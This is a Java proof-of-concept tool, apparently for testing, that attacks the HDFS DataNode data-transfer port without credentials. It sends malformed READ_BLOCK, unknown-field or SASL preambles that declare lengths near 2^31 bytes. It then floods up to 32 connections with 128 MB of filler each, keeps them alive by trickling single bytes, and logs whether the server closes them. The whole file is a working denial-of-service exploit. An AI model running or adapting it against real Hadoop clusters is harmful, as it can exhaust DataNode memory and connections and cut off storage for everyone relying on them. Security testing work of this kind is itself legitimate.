// Raw TCP client of the HDFS DataNode's data-transfer port (default 9866). Plain JDK, no Hadoop classes, no credentials.
// Modes:
//   stall : 20-byte READ_BLOCK preamble (version 28, op 81, vint length L0 = 2^31-1, field 1 header length
//           L1 = 2,147,479,552, field 2 clientName length S = 2,147,475,456), then --x bytes of 'a'.
//   uf    : 00 1C 51 FF FF FF FF 07, then repeated triplets 7A 01 61 (unknown field 15, length 1, 'a').
//   enc   : SASL step-1 message: DE AD BE EF (SASL_TRANSFER_MAGIC_NUMBER), vint length L0 = 2^31-1,
//           field 2 payload (bytes) of length S, then --x bytes of 'a' (DataTransferEncryptorMessageProto).
// Phases: A = open connections (one every --gap s) until --cap, the first server-side close of a held or filling
//         connection (unless --continue-on-close 1), or the phase-A time cap --tcap s;
//         then either P (--post s > 0: every --post-gap s a new connection with --post-x bytes, held)
//         or a plain hold (--hold s); --trickle s (0 = none): send 1 byte to every held connection every that many s;
//         R = close every connection, observe --recover s.
// Usage: java HeaderStall --host 127.0.0.1 --port 9866 --mode stall --cap 32 --x 134217728 --gap 0.25 --trickle 20
//        --post 300 --post-gap 2 --post-x 1048576 --hold 0 --tcap 600 --recover 60 [--continue-on-close 1]
//        [--log headerstall.jsonl] [--dry-run 1]
// One JSON line per event is appended to --log; a one-line summary is printed at the end.
// --dry-run 1 prints the preamble of the chosen mode and exits without connecting.
import java.io.*;
import java.net.*;
import java.util.*;
import java.util.concurrent.*;
import java.util.concurrent.atomic.*;

public class HeaderStall {
  static PrintWriter LOG;
  static synchronized void log(String json) { LOG.println(json); LOG.flush(); }
  static double now() { return System.currentTimeMillis() / 1000.0; }
  static String q(String s) { return "\"" + String.valueOf(s).replace("\\", "\\\\").replace("\"", "'").replace("\n", " ") + "\""; }

  static final long L0 = 2147483647L, L1 = 2147479552L, S = 2147475456L;
  static final byte[] TRIPLET = {0x7A, 0x01, 0x61};

  static void varint(ByteArrayOutputStream b, long v) {
    while (true) {
      if ((v & ~0x7FL) == 0) { b.write((int) v); return; }
      b.write((int) ((v & 0x7F) | 0x80)); v >>>= 7;
    }
  }
  static int vlen(long v) { int n = 1; while ((v & ~0x7FL) != 0) { n++; v >>>= 7; } return n; }

  static byte[] stallPreamble() {
    ByteArrayOutputStream b = new ByteArrayOutputStream();
    b.write(0x00); b.write(0x1C); b.write(0x51);
    varint(b, L0);
    b.write(0x0A); varint(b, L1);
    b.write(0x12); varint(b, S);
    return b.toByteArray();
  }
  static byte[] ufPreamble() {
    ByteArrayOutputStream b = new ByteArrayOutputStream();
    b.write(0x00); b.write(0x1C); b.write(0x51); varint(b, L0);
    return b.toByteArray();
  }
  static byte[] encPreamble() {
    ByteArrayOutputStream b = new ByteArrayOutputStream();
    b.write(0xDE); b.write(0xAD); b.write(0xBE); b.write(0xEF);
    varint(b, L0);
    b.write(0x12); varint(b, S);
    return b.toByteArray();
  }
  static byte[] pre() { return mode.equals("uf") ? ufPreamble() : mode.equals("enc") ? encPreamble() : stallPreamble(); }
  static String hex(byte[] a) { StringBuilder s = new StringBuilder(); for (byte x : a) s.append(String.format("%02X ", x & 0xff)); return s.toString().trim(); }

  static class Conn {
    int i; String phase; Socket s; OutputStream out; volatile boolean held, closed; volatile long sent; long ufPos;
    volatile String closeHow; volatile double closeT; double t0, tFilled;
  }
  static final List<Conn> conns = Collections.synchronizedList(new ArrayList<>());
  static final AtomicInteger serverCloses = new AtomicInteger();
  static volatile boolean closing = false;
  static volatile Conn firstClosed = null;

  static String mode, host; static int port; static boolean continueOnClose;
  static final byte[] BUF = new byte[1 << 20];

  public static void main(String[] a) throws Exception {
    Map<String, String> o = new HashMap<>();
    for (int k = 0; k + 1 < a.length; k += 2) o.put(a[k].replaceFirst("^--", ""), a[k + 1]);
    mode = o.getOrDefault("mode", "stall");
    if (!mode.equals("stall") && !mode.equals("uf") && !mode.equals("enc")) { System.err.println("--mode stall|uf|enc"); System.exit(2); }
    if (o.getOrDefault("dry-run", "0").equals("1")) { System.out.println("preamble " + hex(pre())); System.exit(0); }
    host = o.getOrDefault("host", "127.0.0.1"); port = Integer.parseInt(o.getOrDefault("port", "9866"));
    int cap = Integer.parseInt(o.getOrDefault("cap", "32"));
    long x = Long.parseLong(o.getOrDefault("x", "134217728"));
    double gap = Double.parseDouble(o.getOrDefault("gap", "0.25"));
    int trickle = Integer.parseInt(o.getOrDefault("trickle", "20"));
    int post = Integer.parseInt(o.getOrDefault("post", "0"));
    double postGap = Double.parseDouble(o.getOrDefault("post-gap", "2"));
    long postX = Long.parseLong(o.getOrDefault("post-x", "1048576"));
    int hold = Integer.parseInt(o.getOrDefault("hold", "0"));
    int tcap = Integer.parseInt(o.getOrDefault("tcap", "600"));
    int recover = Integer.parseInt(o.getOrDefault("recover", "60"));
    continueOnClose = o.getOrDefault("continue-on-close", "0").equals("1");
    LOG = new PrintWriter(new FileWriter(o.getOrDefault("log", "headerstall.jsonl"), true));
    Arrays.fill(BUF, (byte) 0x61);
    log("{\"ev\":\"start\",\"t\":" + now() + ",\"mode\":" + q(mode) + ",\"cap\":" + cap + ",\"x\":" + x + ",\"gap\":" + gap
        + ",\"trickle\":" + trickle + ",\"post\":" + post + ",\"post_gap\":" + postGap + ",\"post_x\":" + postX + ",\"hold\":" + hold
        + ",\"tcap\":" + tcap + ",\"preamble\":" + q(hex(pre())) + "}");

    ScheduledExecutorService ses = Executors.newScheduledThreadPool(1);
    if (trickle > 0) {
      ses.scheduleAtFixedRate(() -> {
        int ok = 0, fail = 0; double t0 = now();
        Conn[] arr; synchronized (conns) { arr = conns.toArray(new Conn[0]); }
        for (Conn c : arr) {
          if (c.closed || !c.held) continue;
          try {
            synchronized (c) {
              int b = mode.equals("uf") ? TRIPLET[(int) (c.ufPos++ % 3)] : 0x61;
              c.out.write(b); c.out.flush(); c.sent++;
            }
            ok++;
          } catch (IOException e) { fail++; markClosed(c, "trickle-write:" + e.getMessage()); }
        }
        log("{\"ev\":\"trickle\",\"t\":" + t0 + ",\"ok\":" + ok + ",\"fail\":" + fail + "}");
      }, trickle, trickle, TimeUnit.SECONDS);
    }
    // watchdog: a fill that makes no progress for 15 min aborts the run
    final AtomicLong lastProgress = new AtomicLong(System.currentTimeMillis());
    Thread wd = new Thread(() -> {
      while (true) {
        try { Thread.sleep(5000); } catch (InterruptedException e) { return; }
        if (System.currentTimeMillis() - lastProgress.get() > 900_000L) {
          log("{\"ev\":\"abort_no_progress\",\"t\":" + now() + "}"); System.out.println("abort=no_progress"); System.exit(3);
        }
      }
    }, "watchdog");
    wd.setDaemon(true); wd.start();

    // Phase A
    double tA = now();
    String stop = "cap"; int i;
    for (i = 1; i <= cap; i++) {
      if (!continueOnClose && firstClosed != null) { stop = "server_close"; i--; break; }
      if (now() - tA > tcap) { stop = "time_cap"; i--; break; }
      open(i, "A", x, lastProgress, tA + tcap);
      lastProgress.set(System.currentTimeMillis());
      Thread.sleep((long) (gap * 1000));
    }
    if (i > cap) i = cap;
    Thread.sleep(1000);
    if (stop.equals("cap") && firstClosed != null && !continueOnClose) stop = "server_close_after_cap";
    log("{\"ev\":\"phaseA_end\",\"t\":" + now() + ",\"opened\":" + i + ",\"stop\":" + q(stop) + ",\"held_open\":" + heldOpen()
        + ",\"server_closes\":" + serverCloses.get() + ",\"first_closed\":" + (firstClosed == null ? -1 : firstClosed.i)
        + ",\"first_closed_sent\":" + (firstClosed == null ? -1 : firstClosed.sent) + ",\"bytes_total\":" + bytesTotal() + "}");

    // Phase P (post-endpoint squeeze) or hold
    int j = i;
    if (post > 0) {
      double pEnd = now() + post, next = now();
      while (now() < pEnd) {
        if (now() >= next) { j++; open(j, "P", postX, lastProgress, Double.MAX_VALUE); next += postGap; lastProgress.set(System.currentTimeMillis()); }
        Thread.sleep(100);
      }
      log("{\"ev\":\"phaseP_end\",\"t\":" + now() + ",\"opened_total\":" + j + ",\"held_open\":" + heldOpen()
          + ",\"server_closes\":" + serverCloses.get() + ",\"bytes_total\":" + bytesTotal() + "}");
    } else if (hold > 0) {
      double hEnd = now() + hold;
      while (now() < hEnd) { Thread.sleep(500); lastProgress.set(System.currentTimeMillis()); }
      log("{\"ev\":\"hold_end\",\"t\":" + now() + ",\"held_open\":" + heldOpen() + ",\"server_closes\":" + serverCloses.get()
          + ",\"bytes_total\":" + bytesTotal() + "}");
    }

    // Phase R
    closing = true;
    ses.shutdownNow();
    Conn[] arr; synchronized (conns) { arr = conns.toArray(new Conn[0]); }
    int closedHere = 0;
    for (Conn c : arr) { if (!c.closed) closedHere++; try { c.s.close(); } catch (Exception e) { } }
    log("{\"ev\":\"phaseR_closed\",\"t\":" + now() + ",\"closed_by_client\":" + closedHere + "}");
    lastProgress.set(System.currentTimeMillis() + recover * 1000L);
    Thread.sleep(recover * 1000L);
    String sum = "opened_A=" + i + " opened_total=" + j + " server_closes=" + serverCloses.get() + " first_closed="
        + (firstClosed == null ? -1 : firstClosed.i) + " first_closed_sent=" + (firstClosed == null ? -1 : firstClosed.sent)
        + " bytes_total=" + bytesTotal() + " stop=" + stop;
    log("{\"ev\":\"end\",\"t\":" + now() + ",\"summary\":" + q(sum) + "}");
    System.out.println(sum);
    System.exit(0);
  }

  static int heldOpen() { int c = 0; synchronized (conns) { for (Conn x : conns) if (x.held && !x.closed) c++; } return c; }
  static long bytesTotal() { long c = 0; synchronized (conns) { for (Conn x : conns) c += x.sent; } return c; }

  static void markClosed(Conn c, String how) {
    synchronized (c) {
      if (c.closed) return;
      c.closed = true; c.closeHow = how; c.closeT = now();
    }
    if (closing) return;
    serverCloses.incrementAndGet();
    if (firstClosed == null) firstClosed = c;
    log("{\"ev\":\"server_close\",\"t\":" + c.closeT + ",\"i\":" + c.i + ",\"phase\":" + q(c.phase) + ",\"held\":" + c.held
        + ",\"sent\":" + c.sent + ",\"secs_after_fill\":" + (c.tFilled > 0 ? String.format("%.3f", c.closeT - c.tFilled) : "null")
        + ",\"port\":" + (c.s == null ? -1 : c.s.getLocalPort()) + ",\"how\":" + q(how) + "}");
  }

  static void open(int i, String phase, long x, AtomicLong progress, double deadline) {
    Conn c = new Conn(); c.i = i; c.phase = phase; c.t0 = now();
    try {
      Socket s = new Socket();
      c.s = s;
      s.connect(new InetSocketAddress(host, port), 10000);
      s.setTcpNoDelay(true);
      c.out = s.getOutputStream();
      conns.add(c);
      final InputStream in = s.getInputStream();
      Thread r = new Thread(() -> {
        byte[] b = new byte[4096];
        try {
          while (true) {
            int n = in.read(b);
            if (n < 0) { markClosed(c, "eof"); return; }
            log("{\"ev\":\"bytes_from_server\",\"t\":" + now() + ",\"i\":" + c.i + ",\"n\":" + n + ",\"head\":" + q(hex(Arrays.copyOf(b, Math.min(n, 16)))) + "}");
          }
        } catch (IOException e) { markClosed(c, "read:" + e.getClass().getSimpleName() + ":" + e.getMessage()); }
      }, "reader-" + i);
      r.setDaemon(true); r.start();
      {
        byte[] pre = pre();
        synchronized (c) { c.out.write(pre); c.out.flush(); c.sent += pre.length; }
        long left = x;
        byte[] ub = null;
        if (mode.equals("uf")) { ub = new byte[3 << 18]; for (int k = 0; k < ub.length; k++) ub[k] = TRIPLET[k % 3]; }
        while (left > 0 && !c.closed) {
          if (now() > deadline) { log("{\"ev\":\"fill_time_cap\",\"t\":" + now() + ",\"i\":" + i + ",\"sent\":" + c.sent + "}"); break; }
          int n;
          if (mode.equals("uf")) {
            int off = (int) (c.ufPos % 3);
            n = (int) Math.min(left, ub.length - 3);
            c.out.write(ub, off, n); c.ufPos += n;
          } else {
            n = (int) Math.min(left, BUF.length);
            c.out.write(BUF, 0, n);
          }
          c.sent += n; left -= n;
          progress.set(System.currentTimeMillis());
        }
        c.out.flush();
      }
      c.tFilled = now();
      if (!c.closed) c.held = true;
      double secs = c.tFilled - c.t0;
      log("{\"ev\":\"open\",\"t\":" + c.t0 + ",\"i\":" + i + ",\"phase\":" + q(phase) + ",\"port\":" + s.getLocalPort() + ",\"sent\":" + c.sent
          + ",\"fill_s\":" + String.format("%.3f", secs) + ",\"MBps\":" + String.format("%.1f", c.sent / 1e6 / Math.max(secs, 1e-3))
          + ",\"held\":" + c.held + ",\"closed\":" + c.closed + "}");
    } catch (IOException e) {
      markClosed(c, "write:" + e.getClass().getSimpleName() + ":" + e.getMessage());
      log("{\"ev\":\"fill_error\",\"t\":" + now() + ",\"i\":" + i + ",\"phase\":" + q(phase) + ",\"sent\":" + c.sent + ",\"err\":" + q(e.toString()) + "}");
    } catch (Throwable e) {
      log("{\"ev\":\"open_fail\",\"t\":" + now() + ",\"i\":" + i + ",\"err\":" + q(e.toString()) + "}");
    }
  }
}
